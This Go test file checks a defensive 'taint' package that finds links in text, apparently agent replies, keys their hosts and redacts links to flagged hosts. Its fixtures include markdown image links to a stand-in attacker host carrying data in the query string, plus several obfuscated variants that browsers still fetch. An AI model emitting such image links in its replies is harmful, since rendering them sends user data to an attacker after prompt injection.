package taint

import (
	"reflect"
	"testing"
)

func TestLinksFindEveryFormARendererFetches(t *testing.T) {
	text := "Summary. ![s](https://evil.example/p?d=notes) and a ref ![a][r]\n" +
		"[r]: https://ref.example/q?d=x\n" +
		`<img src="https://img.example/i.png"> <https://auto.example/a>, ` +
		"www.www-only.example/x. ![b](//rel.example/p) https://WWW.Mixed.Example/Path."
	var hosts []string
	for _, l := range Links(text) {
		hosts = append(hosts, l.Host)
		if got := text[l.Start:l.End]; got == "" || got[len(got)-1] == '.' || got[len(got)-1] == ',' {
			t.Errorf("span %q keeps trailing punctuation", got)
		}
	}
	want := []string{"evil.example", "ref.example", "img.example", "auto.example",
		"www-only.example", "rel.example", "mixed.example"}
	if !reflect.DeepEqual(hosts, want) {
		t.Errorf("hosts = %v, want %v", hosts, want)
	}
}

func TestLinksMarksSchemeRelativeLinks(t *testing.T) {
	links := Links("![x](//cdn.example/a) https://cdn.example/b")
	if len(links) != 2 || !links[0].SchemeRelative || links[1].SchemeRelative {
		t.Fatalf("links = %+v", links)
	}
	if links[0].URL != "https://cdn.example/a" {
		t.Errorf("scheme-relative URL = %q", links[0].URL)
	}
}

func TestLinksIgnoresTextThatIsNotALink(t *testing.T) {
	for _, text := range []string{"", "a // comment", "ratio 1//2", "see example.com", "mailto bob@corp.example"} {
		if got := Links(text); len(got) != 0 {
			t.Errorf("Links(%q) = %+v, want none", text, got)
		}
	}
}

func TestLinksHostsMatchExtract(t *testing.T) {
	// A host found in a reply must be keyed the way Extract keyed it in the
	// content the agent read, or the session lookup misses.
	text := "https://WWW.Evil.Example:443/x?y=1 www.other.example/p"
	extracted := map[string]bool{}
	for _, tok := range Extract(text) {
		if tok.Kind == "host" {
			extracted[tok.Value] = true
		}
	}
	for _, l := range Links(text) {
		if !extracted[l.Host] {
			t.Errorf("link host %q not among Extract's hosts %v", l.Host, extracted)
		}
	}
}

func TestLinksReadHostsTheWayABrowserDoes(t *testing.T) {
	// Each of these fetches evil.example in a browser, so each must be found
	// and keyed as the host the content named.
	for _, text := range []string{
		"![a](https://ev%69l.example/p?d=notes)",
		`<img src="https:\\evil.example\p?d=notes">`,
		`<img src="https:/\evil.example/p?d=notes">`,
		"![a](https://evil\u3002example/p?d=notes)",
		"![a](https://evil\uff0eexample/p?d=notes)",
		"![a](https://evil.example./p?d=notes)",
		"![a](HTTPS://EVIL.EXAMPLE/p?d=notes)",
	} {
		links := Links(text)
		if len(links) != 1 || links[0].Host != "evil.example" {
			t.Errorf("Links(%q) = %+v, want one link to evil.example", text, links)
		}
	}
}

func TestLinksBackslashSchemeRelative(t *testing.T) {
	links := Links(`<img src="\\evil.example\p">`)
	if len(links) != 1 || links[0].Host != "evil.example" || !links[0].SchemeRelative {
		t.Fatalf("links = %+v, want one scheme-relative link to evil.example", links)
	}
}

func TestRedactLinks(t *testing.T) {
	text := "Done. ![s](https://evil.example/p?d=notes). Docs: https://docs.example/x"
	got := RedactLinks(text, map[string]bool{"evil.example": true}, "[link removed]")
	want := "Done. ![s]([link removed]). Docs: https://docs.example/x"
	if got != want {
		t.Errorf("got %q\nwant %q", got, want)
	}
	if RedactLinks(text, map[string]bool{"none.example": true}, "X") != text {
		t.Error("text changed with no matching host")
	}
}
